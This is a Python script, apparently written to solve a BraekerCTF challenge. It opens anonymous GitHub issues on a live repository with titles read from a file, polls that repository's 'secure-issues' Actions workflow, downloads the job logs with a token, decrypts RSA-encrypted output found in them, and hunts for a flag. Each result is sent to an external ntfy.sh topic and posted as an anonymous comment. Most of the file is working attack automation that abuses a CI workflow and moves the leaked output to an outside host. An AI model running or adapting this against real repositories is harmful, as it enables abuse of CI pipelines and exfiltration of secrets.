import base64, json, os, re, time, urllib.request, urllib.error, pathlib, subprocess
from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.backends import default_backend
ROOT=pathlib.Path('/tmp/ctfreplay'); ROOT.mkdir(exist_ok=True)
TOPIC=os.environ['TOPIC']; TOKEN=os.environ['GH_TOKEN']; REPO='spipm/Braeker-Workspace'
TITLES=json.loads(pathlib.Path('/tmp/ctfreplay_titles.json').read_text()) if pathlib.Path('/tmp/ctfreplay_titles.json').exists() else json.loads(pathlib.Path('titles.json').read_text())
# Copy titles from checkout; actions/checkout places cwd at repo root.
TITLES=json.loads(pathlib.Path('titles.json').read_text())

def post_json(url, payload, timeout=60):
    data=json.dumps(payload).encode()
    req=urllib.request.Request(url,data=data,headers={'Content-Type':'application/json','User-Agent':'ctf-recovery'})
    with urllib.request.urlopen(req,timeout=timeout) as r: return json.loads(r.read().decode())

def api(url):
    req=urllib.request.Request(url,headers={'Authorization':'Bearer '+TOKEN,'Accept':'application/vnd.github+json','User-Agent':'ctf-recovery'})
    try:
        with urllib.request.urlopen(req,timeout=60) as r: return json.loads(r.read().decode())
    except urllib.error.HTTPError as e:
        return {'_error':e.code,'_body':e.read().decode(errors='replace')[:1000]}

def ntfy(msg):
    try:
        req=urllib.request.Request(f'https://ntfy.sh/{TOPIC}',data=msg.encode('utf-8')[:3800],headers={'Content-Type':'text/plain'})
        urllib.request.urlopen(req,timeout=30)
    except Exception as e: print('ntfy error',e)

def comment(issue, body):
    try:
        post_json(f'https://gitgost.livrasand.com/v1/gh/{REPO}/issues/{issue}/comments/anonymous',{'body':body[:7000]})
    except Exception as e: print('comment error',e)

def decrypt_candidates(log, private_key, title):
    text=log.decode('utf-8','replace')
    blobs=sorted(set(re.findall(r'[A-Za-z0-9+/]{300,}={0,2}', text)))
    out=[]
    for b in blobs:
        if b == title: continue
        try: raw=base64.b64decode(b+'='*((4-len(b)%4)%4), validate=False)
        except Exception: continue
        if len(raw)!=256: continue
        try: pt=private_key.decrypt(raw,padding.PKCS1v15())
        except Exception: continue
        out.append((b,pt))
    return text,out

all_reports=[]
ntfy('REPLAY_START '+str(len(TITLES)))
for idx,title in enumerate(TITLES):
    result={'index':idx,'title_prefix':title[:24]}
    try:
        key=rsa.generate_private_key(public_exponent=65537,key_size=2048,backend=default_backend())
        pub=key.public_key().public_bytes(encoding=serialization.Encoding.PEM,format=serialization.PublicFormat.SubjectPublicKeyInfo)
        body=base64.b64encode(pub).decode()
        start=time.strftime('%Y-%m-%dT%H:%M:%SZ',time.gmtime())
        created=post_json('https://gitgost.livrasand.com/v1/gh/spipm/Braeker-Workspace/issues/anonymous',{'title':title,'body':body,'labels':[]})
        issue=created.get('number'); result['issue']=issue; result['issue_url']=created.get('issue_url')
        ntfy(f'CREATED {idx} issue={issue}')
        run=None
        for poll in range(24):
            time.sleep(5)
            runs=api(f'https://api.github.com/repos/{REPO}/actions/runs?per_page=100')
            for r in runs.get('workflow_runs',[]):
                if r.get('name')=='secure-issues' and r.get('event')=='issues' and r.get('display_title')==title and r.get('created_at','')>=start:
                    run=r; break
            if run and run.get('status')=='completed': break
        if not run:
            result['error']='no completed run'; all_reports.append(json.dumps(result)); ntfy('NO_RUN '+str(issue)); continue
        result['run']=run['id']; result['conclusion']=run.get('conclusion')
        jobs=api(f"https://api.github.com/repos/{REPO}/actions/runs/{run['id']}/jobs?per_page=100")
        job=jobs.get('jobs',[{}])[0]
        jid=job.get('id')
        log=b''
        if jid:
            for attempt in range(6):
                p=subprocess.run(['curl','-sS','-L','-m','90','-H',f'Authorization: Bearer {TOKEN}','-H','Accept: application/vnd.github+json',f'https://api.github.com/repos/{REPO}/actions/jobs/{jid}/logs'],capture_output=True)
                if p.stdout and b'Current runner version' in p.stdout:
                    log=p.stdout; break
                time.sleep(5)
        result['log_bytes']=len(log)
        text,decrypted=decrypt_candidates(log,key,title)
        result['candidate_outputs']=len(decrypted)
        snippets=[]
        for b,pt in decrypted:
            decoded=pt.replace(b'\x00',b'\n').decode('utf-8','replace')
            snippets.append(decoded)
            flag=re.search(rb'(?:BraekerCTF|flag|[A-Za-z0-9_]{2,20})\{[^}\r\n]{1,200}\}',pt,re.I)
            if flag: result['FLAG']=flag.group(0).decode('utf-8','replace')
        result['snippets']=[s[:10000] for s in snippets]
        report=json.dumps(result,indent=2)
        all_reports.append(report)
        ntfy('RESULT '+json.dumps({k:v for k,v in result.items() if k!='snippets'})[:3500])
        if issue: comment(issue, 'REPLAY_RESULT\n'+report[:7000])
        if result.get('FLAG'):
            ntfy('FLAG_FOUND '+result['FLAG'])
            break
    except Exception as e:
        result['exception']=repr(e); all_reports.append(json.dumps(result)); ntfy('ERROR '+repr(e)[:1000])
report='\n\n'.join(all_reports)
(ROOT/'report.json').write_text(report)
ntfy('REPLAY_DONE\n'+report[:3500])
# Also publish to a stable issue as fallback.
try: comment(214,'REPLAY_FINAL\n'+report[:7000])
except Exception: pass
